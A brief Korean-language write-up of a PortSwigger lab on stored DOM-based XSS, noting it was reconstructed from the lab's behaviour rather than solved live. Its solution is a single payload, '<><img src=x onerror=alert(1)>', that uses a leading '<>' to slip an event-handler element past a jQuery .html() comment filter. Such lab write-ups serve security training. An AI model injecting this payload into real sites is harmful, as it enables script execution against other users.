# Stored DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

댓글이 jQuery `.html()`로 렌더링되는 Stored DOM XSS.

## 풀이

```
<><img src=x onerror=alert(1)>
```

## 포인트

- `<>`로 파서를 흔든 뒤 이벤트 요소 삽입.
